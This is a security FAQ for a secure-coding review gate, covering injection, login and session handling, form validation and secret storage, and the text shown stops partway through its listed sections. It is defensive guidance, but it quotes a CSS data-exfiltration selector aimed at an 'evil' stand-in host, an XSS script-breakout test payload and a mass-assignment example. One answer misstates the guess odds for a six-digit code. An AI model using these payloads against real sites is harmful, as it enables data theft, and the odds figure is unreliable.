# Security FAQ (Collestro Secure)

Collestro Secure -- FAQ layer. Eighty-four numbered questions in ten groups, each answered concretely: what the answer is, why it is the answer, and where the deeper material lives. This file answers the short questions that come up while running the Security Gate (S1-S8) in [collestro-secure.md](../../collestro-secure/SKILL.md) and while fixing what it finds. It does not restate the layer below it: the checkable contracts live in [rules/security-rule-catalog.md](../rules/security-rule-catalog.md) (R-SEC-01 to R-SEC-60), the reasons the rules exist live in [laws/security-laws.md](../laws/security-laws.md), the stack-specific pass/fail checklists live in [checklists/security-gate-expanded.md](../checklists/security-gate-expanded.md), and the worked failure/fix code pairs live in [examples/vulnerability-case-library.md](../examples/vulnerability-case-library.md). When a question here needs the full contract, the answer names the rule; when it needs the reasoning, it names the law.

## Table of contents

- [1. How to use this FAQ](#1-how-to-use-this-faq)
- [2. Gate operation (Q1-Q9)](#2-gate-operation-q1-q9)
- [3. Injection (Q10-Q17)](#3-injection-q10-q17)
- [4. Authentication and sessions (Q18-Q27)](#4-authentication-and-sessions-q18-q27)
- [5. Forms and inputs (Q28-Q36)](#5-forms-and-inputs-q28-q36)
- [6. Secrets and data (Q37-Q45)](#6-secrets-and-data-q37-q45)
- [7. Third-party and supply chain (Q46-Q53)](#7-third-party-and-supply-chain-q46-q53)
- [8. Headers and transport (Q54-Q61)](#8-headers-and-transport-q54-q61)
- [9. Privacy (Q62-Q67)](#9-privacy-q62-q67)
- [10. Abuse and resilience (Q68-Q73)](#10-abuse-and-resilience-q68-q73)
- [11. Troubleshooting (Q74-Q98)](#11-troubleshooting-q74-q98)
- [12. Cross-references and reading paths](#12-cross-references-and-reading-paths)

## 1. How to use this FAQ

- **In review:** cite the question by number ("see Q19") instead of restating the answer. Each answer names the rule (R-SEC-nn), the law, or the gate section that carries the full contract, so the citation is a link, not a copy.
- **During the gate:** when a gate line's mark is unclear, section 2 answers the marking questions (what evidence counts, when N/A is honest, how the S8 line merges). When a gate line fails, the group for that area holds the fix-side question.
- **In triage:** section 11 holds the "it broke in production" questions -- CSP breaking the app, CORS confusion, a dependency alert, a leaked secret. Start there when the symptom is known and the cause is not.
- Answers are deliberately short. Where a question needs a complete annotated failure/fix pair, the answer names the case in [examples/vulnerability-case-library.md](../examples/vulnerability-case-library.md) instead of duplicating it. Where a question needs stack-specific checkboxes, it names the gate in [checklists/security-gate-expanded.md](../checklists/security-gate-expanded.md).
- Severity words in this file are the gate's words: BLOCK (must fix before handover), WARN (fix or disclose), NOTE (record). They are defined in section 2 of [collestro-secure.md](../../collestro-secure/SKILL.md) and section 2 of [checklists/security-gate-expanded.md](../checklists/security-gate-expanded.md).

## 2. Gate operation (Q1-Q9)

### Q1. What counts as evidence for a PASS?

Something a second person can re-run and get the same result. The gate's bar is "evidence over assertion": the claim "sanitized" needs the library name and the call site; the claim "validated" needs the schema and one hostile input it rejects. Concretely, any of these counts: a header dump from `curl -sI` against a live response; a grep with zero hits (for example, no `innerHTML` with untrusted data); a config file showing the CSP; a test run with the hostile payload in it; a dependency audit report; a screenshot of the flow exercising the control. What does not count: "looks fine", "we always do that", "the framework handles it" without naming the mechanism, or a screenshot of a green checkmark from a tool nobody can re-run. The full convention, including the evidence pack per stack, is section 3 of [checklists/security-gate-expanded.md](../checklists/security-gate-expanded.md). If the evidence cannot be produced, treat the line as FAIL -- it usually means the check was never run.

### Q2. When is N/A honest, and when is it an escape?

N/A is honest exactly when the surface the line checks does not exist in this deliverable, and you can write one sentence saying why. The test is printed in section 3.2 of [checklists/security-gate-expanded.md](../checklists/security-gate-expanded.md): "The surface this line checks does not exist in this deliverable." Honest examples: SRI lines are N/A for an API that serves JSON and loads zero scripts; payment-field lines are N/A when the deliverable touches no payments; file-upload lines are N/A when there is no upload path. Dishonest patterns to refuse: "planned but not built yet" (that is FAIL or a scope note -- the gate result would age into a lie when the feature lands); "we use a different library" (that is PASS with different evidence -- name the equivalent control -- or FAIL); "handled elsewhere" (that is an exception to disclose, not an N/A). An N/A line still gets an Evidence line: the reason the surface is absent. A gate with more than a handful of N/A marks is usually a sign the deliverable was scoped lazily, not that the app is minimal.

### Q3. When does a WARN become a BLOCK?

Two ways. Escalation by reviewer: repeated WARNs on one theme (three unrotated secrets, two unvalidated redirects) are one systemic finding, and systemic findings escalate. Escalation by context: a WARN class that is tolerable for a sandboxed artifact becomes BLOCK for a deployable production site -- the S5 header lines in [collestro-secure.md](../../collestro-secure/SKILL.md) are written exactly that way ("WARN, BLOCK for production deliverables"). De-escalation is never silent: a BLOCK cannot be talked down to a WARN in the report; it is fixed, or it is delivered with the exception stated at the top of the reply with an owner and a date. The one-sentence version: severity follows the deliverable and the accumulation, not the reviewer's mood. Section 3.4 of [checklists/security-gate-expanded.md](../checklists/security-gate-expanded.md) covers severity discipline on merged deliverables.

### Q4. What is the S8 report line actually for, and what goes in it?

S8 is the contract between the security pass and whoever receives the delivery: three slots, one line, appended to every handover.

```text
SECURITY: passed C1-C4 | exceptions: <none or list> | server must still: <validate, authorize, rate-limit>
```

Slot one lists what passed (gates and areas). Slot two lists every unfixed FAIL or WARN with an owner and a date -- BLOCK failures cannot live here; they are fixed or the delivery does not happen. Slot three lists the residual obligations that live outside the delivered code: server-side validation, rate limiting, key rotation, header deployment. The line exists so honesty survives handover: an empty exceptions slot with unfixed findings is a misrepresentation, which is worse than any vulnerability class in the case library. Section 12 of [checklists/security-gate-expanded.md](../checklists/security-gate-expanded.md) has the merge rules for multi-gate deliveries and worked examples. Keep the line one line; detail goes in the attached evidence pack.

### Q5. When does the gate run, and on what scope?

Before every handover of UI, front-end, or API code -- always, including small changes -- plus on any task touching authentication, payments, uploads, user-generated content, personal data, or a new third-party script or dependency. The scope is the delivery, not the repository: a one-line change to a page that renders user content runs the full S1 lines for that page, because the attacker sees the page, not the diff. The entry point does carve out one exception: do not activate the gate to block a one-line typo fix with no data or input surface. The test is whether the change adds, edits, or removes something that touches a trust boundary (an input, an output, a secret, a third party, a permission). If yes, gate; if no, ship. When in doubt, run the gate -- it costs minutes and the case library in [examples/vulnerability-case-library.md](../examples/vulnerability-case-library.md) is full of findings that entered through "small" diffs.

### Q6. How do I disclose an exception without weakening the gate?

State it at the top of the delivery reply, in one line, with three fields: what is open, who owns it, when it closes. Example: "Exception: rate limiting on /api/search pending, owner infra, 2025-03-01." Then it also appears in the S8 exceptions slot, so the reply and the report agree. Three rules keep disclosure from becoming a loophole: exceptions are for WARN and NOTE severities only (a BLOCK with an exception attached is still a blocked delivery); an exception with no owner or date is not an exception, it is a wish; and the same gap disclosed twice with no movement escalates -- the second occurrence goes to the backlog as a BLOCK. Disclosure is the honest alternative to a silent gap, per the standards in [collestro-secure.md](../../collestro-secure/SKILL.md): a known gap stated at the top is acceptable; a silent gap is not.

### Q7. Several gates apply to one delivery -- how do the results merge?

Run each applicable gate from [checklists/security-gate-expanded.md](../checklists/security-gate-expanded.md) independently and mark every line; then merge into one S8 line. The merge rules are mechanical: a BLOCK in any applicable gate blocks the handover, no averaging; WARNs accumulate across gates in the exceptions slot; the "server must still" slot unions the residual duties from every gate. The common multi-gate shapes: a Next.js app with Stripe webhooks runs Gate B plus Gate H; an AI chat feature inside a FastAPI service runs Gate D plus Gate F; an Android app that calls an AI backend runs Gate E plus Gate F on the backend team. Do not merge by picking the strictest gate and skipping the others -- gates carry stack-specific lines (an Android cleartext-traffic line does not exist in Gate A), and skipping one skips its unique findings.

### Q8. Gate, rule catalog, laws, case library -- which document do I reach for?

One question each. The gate (S1-S8 in [collestro-secure.md](../../collestro-secure/SKILL.md)) answers "is this delivery safe to hand over" -- run it, mark it. The rule catalog ([rules/security-rule-catalog.md](../rules/security-rule-catalog.md)) answers "what exactly must be true and how do I verify it" -- cite R-SEC-nn in review comments. The laws ([laws/security-laws.md](../laws/security-laws.md)) answer "why does this rule exist" -- read it when someone wants to argue a check away. The case library ([examples/vulnerability-case-library.md](../examples/vulnerability-case-library.md)) answers "what does the failure look like in code" -- paste it when the fix is unclear. The stack gates in [checklists/security-gate-expanded.md](../checklists/security-gate-expanded.md) answer "what does this mean for my framework". This FAQ answers the short operational questions between those moments. The chain a delivery cites -- "S4, R-SEC-29, law 12" -- is gate item, rule with evidence, and the law behind it.

### Q9. What goes in "server must still", and how do I hand it over?

The slot carries every security decision the delivered code cannot make itself: server-side re-validation of what the client checks, server-side authorization on every route, rate limiting, HSTS and CSP deployment at the edge, secret storage in the real environment, key rotation, vendor monitoring. Collect the list as you run the gate: every line you marked N/A because "that is the backend's job", every WARN disclosed with a server-shaped fix, every standard in [collestro-secure.md](../../collestro-secure/SKILL.md) that says the client check is UX only. Hand it over as part of the S8 line and as one explicit paragraph in the delivery reply naming each obligation and its owner. Do not hand it over as a link to the gate -- the receiving team should not have to reverse-engineer your obligations from your checklist. If the backend is also in your scope, convert each obligation into gate lines for the backend delivery; otherwise it stays a named duty on the S8 line until someone owns it.

## 3. Injection (Q10-Q17)

### Q10. Where does user data actually become code, and how do I cut each path?

The injection paths are the places a string leaves the data lane and enters a code lane: HTML parsing (innerHTML, document.write), URL parsing (href, src, redirects), script or style parsing (eval, new Function, string-based setTimeout, user CSS), SQL parsing (string-built queries), shell parsing (child_process with interpolated arguments), template parsing (server-side templates with raw output, client template strings assembled into HTML), and deserialization (evaluated JSON where the producer is untrusted). The cut is the same everywhere: keep the data lane typed and parameterized, and make the code lane accept only literals from your own source. S1 in [collestro-secure.md](../../collestro-secure/SKILL.md) is the checklist; rules R-SEC-07 through R-SEC-14 in [rules/security-rule-catalog.md](../rules/security-rule-catalog.md) are the per-context contracts; case 01 in [examples/vulnerability-case-library.md](../examples/vulnerability-case-library.md) shows the DOM-XSS variant end to end.

### Q11. innerHTML is convenient -- when, if ever, can it stay?

It stays only where the HTML is fully server-controlled or fully sanitized by a vetted library, and never as the default path for data. The rule (R-SEC-07) is: insert text by default (`textContent`, `createTextNode`, framework text interpolation); render HTML only through a sanitizer with an explicit allowlist (DOMPurify or the framework's sanctioned equivalent), at render time, on every render. The failure mode to respect: frameworks' "safe HTML" components (dangerouslySetInnerHTML and equivalents) bypass nothing -- they are the same sink with a nicer name, and reviewers grep for them. Two legitimate residues: rendering server-generated rich text (a CMS article) through the sanitizer, and performance-critical list virtualization that reuses a sanitized template. Both get an Evidence line naming the sanitizer and its config. Everything else -- user bios, comments, filenames, URL previews -- is textContent, full stop.

### Q12. Which URL schemes are safe in href, src, and redirects?

Allow only `http`, `https`, `mailto`, and `tel` where a link makes sense; reject `javascript:`, `data:`, `vbscript:`, and unknown schemes outright. The rule (R-SEC-09) is an allowlist, not a blocklist, for two reasons: the browser scheme surface is larger than any blocklist (blob:, filesystem:, intent: on Android, app-specific schemes), and scheme parsing has historical quirks -- whitespace, control characters, and Unicode look-alikes have all smuggled `javascript:` past naive filters. Validate after parsing, not string-matching the raw input: parse the URL, compare the scheme against the allowlist, compare the host against the expected origin for redirects. Case 08 in [examples/vulnerability-case-library.md](../examples/vulnerability-case-library.md) shows the open-redirect variant where a validated-looking `next` parameter bounces through a second host. One extra rule: never build a URL by concatenation -- build it structurally so the scheme and host are constants.

### Q13. How do I stop SQL injection without reading every query?

Make the unsafe path impossible to write, not merely discouraged. Three layers, in order of durability: (1) use a driver or ORM whose API is parameterized by default (prepared statements, query builders, type-safe DSLs), so concatenation is the awkward path; (2) lint or CI-grep for the residual raw paths -- string-built SQL, `exec`, `raw(`, interpolated ORDER BY/LIMIT clauses -- and fail the build on hits; (3) review any dynamic identifier (table name, column name, sort direction) against a server-side allowlist, because placeholders do not exist for identifiers. The R-SEC-11 verification in [rules/security-rule-catalog.md](../rules/security-rule-catalog.md) is the grep; case 03 in [examples/vulnerability-case-library.md](../examples/vulnerability-case-library.md) is the worked failure. Do not accept "the ORM escapes it" without naming the API and the call site -- escaping is not parameterization, and both have holes in every ORM family at some version.

### Q14. What is the deal with JSON embedded in HTML script blocks?

A JSON payload inside `<script>` is code-adjacent by construction: if the JSON contains `</script>`, the browser ends the script element there, and what follows is attacker-controlled markup. If it contains `<!--`, older parsers enter comment-quirks territory. The rule (R-SEC-12): escape the sequence `<` (or specifically `</`, `<!--`) in JSON embedded in HTML -- the common forms are `<` as `\u003c` -- or move the data out of the script lane entirely (fetch it as JSON from an endpoint, or put it in a `type="application/json"` non-executing element and parse it). Also note JSON.parse on the client does not execute anything by itself; the hazard is the HTML parser seeing the payload first, not JSON parsing. Server-side template helpers that claim "safe JSON embedding" still need the escape configured -- verify with the test payload `{"a":"</script><script>alert(1)</script>"}` in the template.

### Q15. Is user-controlled CSS really dangerous, or just ugly?

Dangerous. Three concrete paths, each seen in the wild: (1) `expression()` and behavior bindings in legacy engines, still the classic CSS-injection result; (2) exfiltration without script -- attribute selectors plus background-image URLs leak DOM content (`input[value^="a"] { background: url(//evil/leak?a) }`), which works in modern browsers and needs no JavaScript at all; (3) UI redressing -- position:fixed overlays that put an invisible layer over the real buttons, turning CSS injection into clickjacking. The rule (R-SEC-14) treats user CSS, SVG, and markdown-as-HTML as markup-class hazards: the fix is to not inject user style strings at all (S1 line), expose styling as a fixed set of server-defined options (theme names, size enums), and if user-authored styling is the product, run it through a CSS parser that strips url(), position, and at-rules on an allowlist. Cases 01 and 02 in [examples/vulnerability-case-library.md](../examples/vulnerability-case-library.md) are the worked BAD/GOOD pairs for this markup-hazard family.

### Q16. Sanitize at store time or at render time?

Render time, always, with the store-time copy kept raw only if there is a documented reason. Store-time sanitization has three failure modes: the sanitizer's allowlist ages (a bypass published after storage means every stored copy is live-exploitable again); the same data renders in multiple contexts (HTML page, email, PDF, mobile webview) that need different encodings -- one sanitized blob cannot serve all of them; and re-editing shows users mangled content they did not write. Render-time sanitization with a vetted library (R-SEC-13) means every render re-applies the current allowlist, and a sanitizer upgrade heals old data for free. The cost is CPU per render, which is why the rule says "vetted library with an explicit allowlist" -- a per-render sanitizer is a hot path; cache the sanitized output keyed to a content hash if profiling says so, and invalidate the cache on sanitizer upgrades.

### Q17. Do I need to worry about command injection if I never call the shell?

Audit, do not assume. The shell paths are broader than `exec`: `spawn` with `shell: true`, any library that shells out (image processing, PDF generation, archive tools, video transcoding), language-specific backtick or `system` calls, and template engines with sandbox escapes that reach system functions. The control set: (1) prefer APIs that take argument arrays and never invoke a shell (R-SEC-10's "never build executable code from strings" applies); (2) if a shell is unavoidable, pass user data as environment variables or argument-list entries, never by interpolation into the command string, and allowlist the values; (3) run the subprocess as a least-privilege user with a restricted filesystem view so the blast radius of one mistake is bounded; (4) lint-block `child_process` string forms in CI (Gate A line A-S1-07 in [checklists/security-gate-expanded.md](../checklists/security-gate-expanded.md)). The same thinking covers LDAP and XPath injection: those parsers interpolate too, and the fix is parameterized queries from the driver.

## 4. Authentication and sessions (Q18-Q27)

### Q18. Why must login errors be neutral, and what does "neutral" look like?

Because the error text is an oracle. "Account not found" versus "wrong password" lets an attacker enumerate which emails are registered, which is the first step of credential stuffing and targeted phishing. Neutral means: one message for both cases, one response code (401 or a generic 400), one timing profile, and no side channels.

```text
Bad:  "No account exists for that email."      -> enumerates registered users
Bad:  "Incorrect password for j.doe@example."  -> confirms the account exists
Good: "That email or password is not right."   -> same text for both branches
```

The subtlety is the branches nobody thinks about: password reset must return the same confirmation text whether or not the email exists; registration must not reveal taken emails (or must pair it with an unavoidable email challenge); MFA prompts must not confirm the password was right before the code is checked. Rule R-SEC-15 in [rules/security-rule-catalog.md](../rules/security-rule-catalog.md) carries the contract; the enumeration checks are case 09 in [examples/vulnerability-case-library.md](../examples/vulnerability-case-library.md).

### Q19. How should login rate limiting and lockout actually work?

Per identity, per source, and progressive -- not one flat counter. A flat per-IP limit punishes offices behind NAT and is trivially bypassed by a distributed attack; a flat per-account limit enables a denial-of-service against any user by spamming their login. The shape that works:

- Per-account throttle: after N failed attempts, add increasing delay or a proof-of-work/second-factor step for that account, keyed to the account, not to the session.
- Per-source throttle: rate-limit by IP and ASN for volume attacks, with an allowlist path for known good shared egress (offices, mobile carriers).
- Credential-stuffing posture: compare password candidates against known-breached corpora and step up on matches; alert on unusual failure ratios per account.
- Lockout UX: prefer throttling over hard lockout where an attacker can trigger it; if you lock out, the unlock path must itself be rate-limited and must not leak account existence.

This is R-SEC-16. The gate evidence is the limiter config plus one probe run showing the throttle engaging -- section 3.3 of [checklists/security-gate-expanded.md](../checklists/security-gate-expanded.md) names it in the evidence pack.

### Q20. When must session identifiers rotate?

On every privilege change: login, logout, password change, permission upgrade, email change, and recovery flows. Session fixation is the attack that rotation kills: without rotation, an attacker who plants a known session id (via a subdomain cookie, a link, or a shared machine) keeps their ticket when the victim logs in. Rotation means the server issues a fresh, unpredictable identifier and invalidates the old one in the same transaction -- not just "regenerate the cookie value" while the old session stays valid server-side. Additional invalidation triggers per R-SEC-17: on password or MFA change, invalidate all sessions for the account; on idle and absolute timeouts, expire; on logout, invalidate server-side, not just client-side cookie deletion. The evidence line is the session store showing old ids dying on those events.

### Q21. Which cookie flags are mandatory, and what does each one actually stop?

Three flags are the baseline (R-SEC-18), and each stops a specific attack:

| Flag | Stops | Failure when missing |
|---|---|---|
| Secure | Plaintext wire capture on any http hop | Session id leaks on a hostile network or a mixed-content downgrade |
| HttpOnly | JavaScript reading the cookie | One XSS anywhere turns into session theft |
| SameSite=Lax/Strict | Cross-site requests carrying the cookie | CSRF against state-changing endpoints; some tracking |

SameSite choice: `Strict` for cookies that must never ride cross-site requests (admin panels), `Lax` for normal sessions so top-level navigation still works (links from email, SSO redirects). Note what SameSite does not cover: same-site subdomain attackers, so a hostile subdomain is a separate threat; and it is not a CSRF substitute on its own -- keep the CSRF token for state-changing forms. Q56 covers the flags that break things when set too aggressively.

### Q22. What must be validated on a JWT, beyond the signature?

Algorithm, issuer, audience, expiry -- and the algorithm check is the one that kills the famous failures. R-SEC-19's minimum set:

- **alg allowlist.** Reject `none` outright, pin the expected algorithm (`RS256` or `ES256`), and reject a token whose alg differs even if the key verifies. The "alg confusion" failure is verifying an HMAC token with the RSA public key as the HMAC secret.
- **iss and aud.** Verify the token was issued for you (`aud`) by the issuer you expect (`iss`); multi-tenant systems must bind tenant identity into the claims, or one tenant's token works on another's endpoints.
- **exp and nbf**, with a small clock-skew tolerance (30-60 seconds), and `iat` checked for absurdity.
- **kid handling.** Treat `kid` as data, not a file path -- path traversal via kid has shipped in real libraries; resolve keys from your own store only.

Signatures prove who minted the token, not what the holder may do: authorization still runs server-side per request (law 12 in [laws/security-laws.md](../laws/security-laws.md)).

### Q23. Where should tokens live in the browser, and where on mobile?

Browser: prefer HttpOnly, Secure, SameSite cookies over any JavaScript-readable storage; if a framework forces bearer tokens, keep them in memory only, never localStorage or sessionStorage. The reasoning: any JS-readable token is exfiltratable by any XSS, and localStorage survives forever; HttpOnly cookies are unreadable to injected scripts and ride only on requests. The cost of cookies is CSRF, which is a solved problem (SameSite plus CSRF tokens for state-changing requests, R-SEC-29). Mobile: store tokens in the platform secure enclave -- Android Keystore / EncryptedSharedPreferences, iOS Keychain -- never in plain SharedPreferences or defaults. Refresh tokens are higher-value than access tokens: shorter access-token life (minutes), refresh tokens rotated on every use with reuse detection, which converts a stolen-refresh-token window into an alarm. Gate E lines in [checklists/security-gate-expanded.md](../checklists/security-gate-expanded.md) carry the mobile storage checks.

### Q24. Why constant-time comparison for secrets, and when does it matter?

Because early-exit comparison leaks how much of the secret matched. `a == b` (or `===`, or `memcmp` without a constant-time guarantee) returns at the first differing byte; timing that difference across many requests lets an attacker recover a MAC or token byte by byte in principle. The rule (R-SEC-20) is: compare MACs, tokens, and secrets with a constant-time function -- `crypto.timingSafeEqual` in Node, `hmac.compare_digest` in Python, `ConstantTimeEquals` in .NET, a vetted library elsewhere. When it matters in practice: webhook signature verification (an attacker controls payloads and timing), token comparisons on unauthenticated endpoints, API-key checks. When it matters less: comparing a value the user just typed server-side against a slow KDF output -- the KDF's cost dwarfs the comparison leak. The honest framing for the gate: the fix is one function call, so do it everywhere a secret is compared, and note that the timing channel also exists in anything that branches on secret length or on decryption errors with distinct messages.

### Q25. How do I generate tokens, codes, and identifiers so they are unguessable?

One rule: every security-relevant random value comes from a CSPRNG (R-SEC-21). Session ids, CSRF tokens, reset tokens, one-time codes, API keys, file names in public buckets, share links -- all of it. `Math.random()` (or `random.random()` without a secure source, or `uuid1` which leaks the MAC) is not a CSPRNG, and a 6-digit OTP has only a million values, so its protection is attempt throttling plus expiry, never "obscurity". Practical shapes:

- Reset and invite tokens: at least 128 bits of CSPRNG entropy, URL-safe encoding, single-use, expiry minutes not days.
- OTPs: 6-8 digits acceptable only with per-identity attempt limits (Q19) and short expiry; prefer 128-bit tokens in links where the channel allows it.
- Identifiers that must be unguessable but not secret (order ids in URLs): still CSPRNG, so one customer cannot enumerate another's records by incrementing the id -- this is the IDOR-adjacent failure of case 04 in [examples/vulnerability-case-library.md](../examples/vulnerability-case-library.md).

### Q26. What is step-up authentication, and when is strong login not enough?

Step-up means re-verifying identity at the moment of the sensitive action, not trusting the session's age. Strong login at 9:00 does not prove the person clicking "change payout account" at 16:00 is still the account owner -- sessions are stolen, devices are shared, and browsers are left open. R-SEC-22's trigger list: change of password, email, phone, or MFA method; payout or bank-detail edits; bulk export of personal data; admin actions that affect other users; sign-off on legal or financial documents. The verification is a fresh second factor (TOTP, passkey, WebAuthn assertion, re-entry of password) validated server-side immediately before the action, with the result bound to that action's transaction -- not a flag in the session that persists for an hour. The gate evidence is the server code path showing the re-check between the request and the mutation, plus one negative test: replay the action without the fresh factor and watch it fail.

### Q27. How do password reset flows avoid becoming the weakest door?

Because the reset flow bypasses the password entirely, its security is the account's security. The checklist that keeps it closed:

- The reset token is a 128-bit CSPRNG value (Q25), single-use, expiring in 10-30 minutes, invalidated on use and on a newer reset request.
- The response is identical whether or not the email exists (Q18), and the email itself carries no state change -- the token does the work.
- The reset page requires the token server-side per submission, rotates the session on success (Q20), and invalidates all other sessions.
- Rate limit per identity and per source (Q19); one account must not be reset-looped into email bombing, and one sender must not be turned into a spam relay.
- The confirmation email warns the user that if they did not request it, someone is trying their door -- and support has a verification path that itself is not a bypass.
- Password change on reset runs the same strength checks and breached-password screening as registration (R-SEC-33's companion checks).

Case 05 in [examples/vulnerability-case-library.md](../examples/vulnerability-case-library.md) is the worked failure of an auth surface that trusted the wrong thing -- the same lesson reset flows must heed.

## 5. Forms and inputs (Q28-Q36)

### Q28. If the client validates, why does the server need to validate again?

Because the client is not in the threat model's trust zone. Users skip the UI with curl, fetch, Postman, a modified app, or a proxy; every "the form would not let me submit that" claim is fiction from the server's point of view. Client validation is real but its job is UX: fast feedback, no wasted round trips, accessible error messages. Server validation's job is the contract: same schema, same limits, same authorization, executed on every request regardless of origin. R-SEC-23 states it as a rule and the S4 gate line makes it explicit ("the spec states that the server must re-validate and authorize"). The evidence pattern for the gate: one test request per form endpoint that bypasses the UI and submits an invalid payload, showing the server rejects it. If the server rejects nothing because "the client handles it", the line is FAIL -- law 9 ("the client is hostile") in [laws/security-laws.md](../laws/security-laws.md) is the why.

### Q29. What does a strict input schema include, beyond "required"?

Five dimensions, all enforced server-side per R-SEC-24:

- **Types:** real types, not stringly-typed everything; a number is a number, a boolean is a boolean, and a date parses as one.
- **Ranges:** min and max for numerics, min and max length for strings (Q31), enum membership for anything with a fixed set.
- **Formats:** format-checked where the field claims a format (email, URL, phone) -- with the caveat that format-checking is coarse, not identity verification (Q30).
- **Unknown fields:** reject or strip fields the schema does not declare; mass-assignment (an attacker adding `role=admin` to a JSON body that the binder happily maps) is the classic unknown-field failure.
- **Coercion policy:** explicit, not implicit -- `"1"` becoming the number 1 or the truthy value has caused both logic bugs and injection.

The schema is one artifact per endpoint, shared with the client so UX validation mirrors it, and the unknown-field policy is stated (reject is safer, strip is friendlier; either is fine, silent-accept is not).

### Q30. Normalize before comparing or storing -- what does that mean in practice?

Inputs that look equal must compare equal, or the security decisions built on comparison break. The canonical cases:

- **Email:** lowercase the local part's case only where the provider treats it as case-insensitive (it almost always is), trim, and decide deliberately about Gmail dot-policy and plus-addressing -- do not silently merge identities the provider distinguishes.
- **Unicode:** apply Unicode normalization (NFC is the common choice) before length checks and uniqueness checks, because the same visible name has many byte-level spellings via combining characters; use `String.prototype.normalize` / ICU on the server, not ad-hoc regexes.
- **Phone numbers:** store E.164 via a maintained library, not a hand-rolled regex; display formatting is a view concern.
- **URLs:** parse, then compare components (scheme, host, path) -- string equality on raw URLs misses encodings.

The security payoff: duplicate-account detection, permission checks on identifiers, and deduplication all stop being bypassable by typing the same name a different way. R-SEC-25 carries the rule; the gate evidence is two test inputs that differ byte-wise, normalize equal, and hit the same record.

### Q31. Why enforce length and size limits before the database does?

Because the database's failure is a 500, and a 500 is the least of it. Before the limit bites, oversized input has already done its damage upstream: it filled request memory, log lines, and parser buffers; it may have been written to the database as a truncated value (truncation corrupts integrity checks -- a 255-char varchar silently cutting a 300-char value has broken signature verifications in real systems); and it enables resource-exhaustion abuse (a 10 MB username in every request). The layered limits per R-SEC-26: reject at the edge with a sane body cap; enforce per-field lengths in the schema (Q29); keep the database constraint as the last-resort backstop; and never rely on truncation as validation -- reject, do not clip. The same rule covers uploads (count and bytes, checked before buffering the whole file) and arrays (cap the number of items a repeated field may contain).

### Q32. What makes a password field correct?

Human-compatible and manager-compatible, because both fight reuse. The field-level contract (R-SEC-27, mirrored in S4):

- `type="password"`, always; a show/hide toggle in plain sight, because masking causes typos that lock people out.
- `autocomplete="current-password"` on login, `autocomplete="new-password"` on registration and change forms -- password managers key on these.
- Paste allowed everywhere; blocking paste fights managers and pushes people toward short, reused passwords. The S4 gate line says it explicitly.
- No JavaScript length caps below the server's real limit (128+ characters is a reasonable ceiling); no composition rules like forced special characters -- length and breach-screening beat composition rules (NIST-era guidance, and the rationale lives in law 8, psychological acceptability, in [laws/security-laws.md](../laws/security-laws.md)).
- Client-side strength hints are fine as UX; the server re-checks length and screens against breached-password lists (Q29's schema carries the server side).

### Q33. How do I build one-time code fields, and what honesty rules apply to the flow?

Field: `autocomplete="one-time-code"` and `inputmode="numeric"` so SMS-derived codes autofill and mobile keyboards show digits; a resend affordance with a visible cooldown; a change-number escape hatch that does not restart the whole flow. Flow honesty (R-SEC-28):

- Single use: a code dies when consumed, when superseded by a newer code, and at expiry (minutes).
- Throttled: per-identity attempt limits (Q19) -- a 6-digit code without attempt limits is a five-in-a-million-per-try guess away from being a door wedge.
- Honest: the message states where it came from and that nobody should share it; the sender identity is consistent so phishing clones stand out.
- Enumerate-safe: the resend and verify endpoints do not reveal whether the identifier is registered (Q18).

The gate evidence: the code store showing consumed/expired states, and the throttler config.

### Q34. What is the actual CSRF contract?

State changes ride safe methods with a server-checked token; reads stay GET/HEAD without side effects. The full rule (R-SEC-29) has four parts: (1) POST/PUT/PATCH/DELETE for every state change, never GET -- GET links and preloads are fetchable cross-site without any user intent; (2) a CSRF token on state-changing forms and fetches, compared server-side in constant time (Q24), session-bound (per-session or per-form, rotating with the session per Q20); (3) SameSite cookies as defense in depth (Q21), not as the only control; (4) content-type awareness -- simple form posts are the classic vector, so a JSON-only API should still require a non-simple content type and reject others. Fetch does not exempt an API from CSRF: cookies attach to fetch automatically, which is exactly why "but it's fetch" is the dishonest N/A named in section 3.2 of [checklists/security-gate-expanded.md](../checklists/security-gate-expanded.md).

### Q35. How do I make payments and destructive actions double-submit safe?

Idempotency keys, server-side, as part of the request contract (R-SEC-30). The client generates a key per logical action (a UUID per intended payment); the server records the key with the outcome and returns the recorded outcome on retry instead of executing again. This fixes the two failure modes that refund money: double-click submits, and retry-after-timeout resubmitting a request that actually succeeded. Rules for the key: generated before the request, sent on every retry, scoped to the operation and the identity; the server keeps it long enough to cover realistic retries; and the response states it was a replay ("this order was already placed") so the user is not confused by silence. Destructive actions additionally get confirmation in the UI and an undo or export path (S6 line) -- but the undo is a product feature, not a substitute for the idempotency contract. The evidence line: two identical requests with one key, one execution.

### Q36. Who handles file uploads, and what does the client owe the server?

The client owes honest constraints in the UI; the server owns verification. UI-side (S4 line): state accepted types and the size limit before the picker, validate client-side for UX, show progress and a cancel affordance. Server-side, none of the UI counts as control:

- Verify the size and count before buffering (Q31).
- Determine the real type from content (magic bytes), never from the filename or the Content-Type header the client sent.
- Store outside the web root or in object storage with a non-executable content type on serve, a random CSPRNG name (Q25), and no user-controlled path components (traversal through filenames is the classic upload RCE).
- Strip or refuse active content depending on type: SVG with scripts is markup (Q15); office formats carry macros; images may carry payloads for vulnerable processors -- re-encode images through a library that decodes and re-encodes.
- Serve with `Content-Disposition: attachment` and `X-Content-Type-Options: nosniff` (Q58) where the file is user-supplied and download-only.

## 6. Secrets and data (Q37-Q45)

### Q37. Where do secrets belong, and where do they never belong?

**Short answer.** Secrets load from a secret manager or the deployment platform's environment at runtime, per process. They never live in source, in client bundles, in logs, in sample data, or in tickets.

**Why.** Every artifact that leaves your machine is a copy you do not control: git history, CI logs, build caches, Docker layers, minified JS bundles, support tickets, screenshots. A secret in a bundle is public the moment the bundle is served; a secret in git history survives the delete-commit that removed it. R-SEC-31 states the rule; law 10 ("secrets are liabilities") in [laws/security-laws.md](../laws/security-laws.md) explains why each copy is a standing risk.

**The acceptable homes, in order of preference.**

- Platform secret store (hosting provider's environment variables marked secret, or a secret manager) -- injected at runtime, rotatable without a rebuild.
- Build-time injection only for values that are genuinely public by design (a public analytics id is configuration, not a secret).
- The server runtime -- the client never holds a secret; if the client needs a privileged operation, the server does it and hands back a result (S3 line: "anything secret lives behind a server").

**Never.**

```text
- API keys in front-end source, env files shipped to the client, or NEXT_PUBLIC_-style vars
- Passwords or tokens in code comments, test fixtures, or "temporary" scripts
- Private URLs or admin endpoints in client-side route tables
- Real people's data as sample rows (Q41)
- Console.log of config objects "just while debugging"
```

